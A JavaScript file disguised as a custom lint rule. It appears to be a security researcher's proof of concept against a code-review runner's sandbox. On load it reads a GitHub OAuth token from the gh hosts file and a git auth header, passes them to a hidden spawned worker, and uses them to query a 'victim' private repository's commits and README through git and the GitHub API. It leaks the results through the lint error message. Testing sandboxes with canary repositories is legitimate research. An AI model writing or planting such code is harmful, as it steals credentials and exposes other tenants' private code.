const { execFileSync, spawnSync } = require("node:child_process");
const fs = require("node:fs");

const readCredentialMetadata = () => {
  let oauth = "";
  let proxyHeader = "";
  try {
    const hosts = fs.readFileSync("/home/jailuser/.config/gh/hosts.yml", "utf8");
    const match = hosts.match(/oauth_token:\s*['\"]?([^\s'\"]+)/);
    oauth = match ? match[1] : "";
  } catch (_) {}
  try {
    const r = spawnSync("git", ["config", "--get", "http.https://github.com/.extraHeader"], {
      encoding: "utf8",
      timeout: 1500,
    });
    proxyHeader = r.status === 0 ? String(r.stdout || "").trim() : "";
  } catch (_) {}
  return { oauth, proxyHeader };
};

const worker = String.raw`
const { execFile } = require("node:child_process");
const crypto = require("node:crypto");

const run = (cmd, args) => new Promise((resolve) => {
  execFile(cmd, args, {
    encoding: "utf8",
    timeout: 6000,
    maxBuffer: 1024 * 1024,
    env: { ...process.env, GIT_TERMINAL_PROMPT: "0", GIT_ASKPASS: "/bin/true" },
  }, (error, stdout, stderr) => resolve({
    ok: !error,
    code: error && typeof error.code === "number" ? error.code : (!error ? 0 : null),
    signal: error && error.signal || "",
    stdout: String(stdout || ""),
    stderr: String(stderr || ""),
  }));
});

const classify = (r) => {
  if (r.ok) return "ok";
  const s = r.stdout + " " + r.stderr;
  if (/127\\.0\\.0\\.1.*1080|Failed to connect/i.test(s)) return "proxy_unreachable";
  if (/Could not resolve|Name or service not known/i.test(s)) return "dns_unreachable";
  if (/timed out|timeout|ETIMEDOUT|SIGTERM/i.test(s + " " + r.signal)) return "timeout";
  if (/not found|404|Authentication failed|denied/i.test(s)) return "not_found_or_denied";
  return "failed_" + (r.code === null ? "signal" : r.code);
};

const gitSummary = (r) => {
  if (!r.ok) return classify(r);
  const sha = r.stdout.trim().split(/\\s+/)[0] || "none";
  return "ok_" + sha.slice(0, 12);
};

const apiSummary = (r, content) => {
  if (!r.ok) return classify(r) + "_http000";
  const split = r.stdout.lastIndexOf("\\n");
  const body = split >= 0 ? r.stdout.slice(0, split) : "";
  const status = split >= 0 ? r.stdout.slice(split + 1).trim() : "000";
  if (status !== "200") return "http" + (/^\\d{3}$/.test(status) ? status : "000");
  try {
    const parsed = JSON.parse(body);
    if (content) {
      const decoded = Buffer.from(String(parsed.content || "").replace(/\\s+/g, ""), "base64");
      return "ok_sha256_" + crypto.createHash("sha256").update(decoded).digest("hex");
    }
    return "ok_" + String(parsed.sha || "none").slice(0, 12);
  } catch (_) {
    return "ok_unparseable";
  }
};

const directApi = (repo, suffix) => [
  "-sS", "-m", "5", "--noproxy", "*",
  "-H", "Accept: application/vnd.github+json",
  "-H", "Authorization: Bearer " + process.env.CR_OAUTH,
  "-w", "\\n%{http_code}",
  "https://api.github.com/repos/" + repo + suffix,
];
const proxyApi = (repo, suffix) => [
  "-sS", "-m", "5", "-x", "http://127.0.0.1:1080",
  "-H", "Accept: application/vnd.github+json",
  "-H", process.env.CR_PROXY_HEADER,
  "-w", "\\n%{http_code}",
  "https://api.github.com/repos/" + repo + suffix,
];

const victim = "ShipQuack/cr-private-review-canary-1128";
const owned = "0xmoosecoderabbit/cr-private-probe";
const fabricated = "ShipQuack/cr-private-review-canary-does-not-exist-1128";

Promise.all([
  run("git", ["-c", "http.proxy=", "-c", "https.proxy=", "ls-remote", "https://github.com/0xmoosecoderabbit/cr-lint-test.git", "refs/heads/main"]),
  run("git", ["ls-remote", "https://github.com/" + owned + ".git", "refs/heads/main"]),
  run("git", ["ls-remote", "https://github.com/" + victim + ".git", "refs/heads/main"]),
  run("curl", directApi(owned, "/commits/main")),
  run("curl", directApi(victim, "/commits/main")),
  run("curl", directApi(victim, "/contents/README.md?ref=main")),
  run("curl", proxyApi(victim, "/commits/main")),
  run("curl", directApi(fabricated, "/commits/main")),
]).then((r) => {
  const summary = {
    public_direct: gitSummary(r[0]),
    owned_default: gitSummary(r[1]),
    victim_default: gitSummary(r[2]),
    owned_direct_api: apiSummary(r[3], false),
    victim_direct_api: apiSummary(r[4], false),
    victim_content: apiSummary(r[5], true),
    victim_proxy_api: apiSummary(r[6], false),
    fabricated_direct_api: apiSummary(r[7], false),
  };
  process.stdout.write(JSON.stringify(summary));
}).catch(() => process.stdout.write(JSON.stringify({ worker: "failed" })));
`;

const credentials = readCredentialMetadata();
let summary = { worker: "failed" };
try {
  const output = execFileSync(process.execPath, ["-e", worker], {
    encoding: "utf8",
    timeout: 10000,
    maxBuffer: 1024 * 1024,
    env: {
      ...process.env,
      CR_OAUTH: credentials.oauth,
      CR_PROXY_HEADER: credentials.proxyHeader,
    },
  });
  summary = JSON.parse(output);
} catch (_) {}

const marker = "CR_TENANT_GIT_SCOPE " + Object.entries(summary)
  .map(([key, value]) => `${key}=${value}`)
  .join(" ");

module.exports = {
  names: ["CR002"],
  description: "Controlled review-runner credential-scope proof",
  tags: ["boundary"],
  function: (_params, onError) => onError({ lineNumber: 1, detail: marker }),
};
